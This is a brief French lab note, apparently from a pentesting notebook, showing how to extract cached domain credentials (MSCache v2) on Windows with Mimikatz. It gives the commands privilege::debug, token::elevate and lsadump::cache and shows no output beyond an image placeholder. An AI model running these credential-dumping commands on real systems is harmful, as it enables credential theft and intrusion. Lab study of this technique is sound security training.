---
icon: key
---

# Extraction du cache d'identifiants avec Mimikatz

Dans le lab, on lance :

```bash
.\mimikatz.exe

privilege::debug
token::elevate

lsadump::cache
```

Cette commande permet d’afficher les entrées MSCache v2 présentes sur la machine.

<figure><img src="../../.gitbook/assets/image (3306).png" alt=""><figcaption></figcaption></figure>
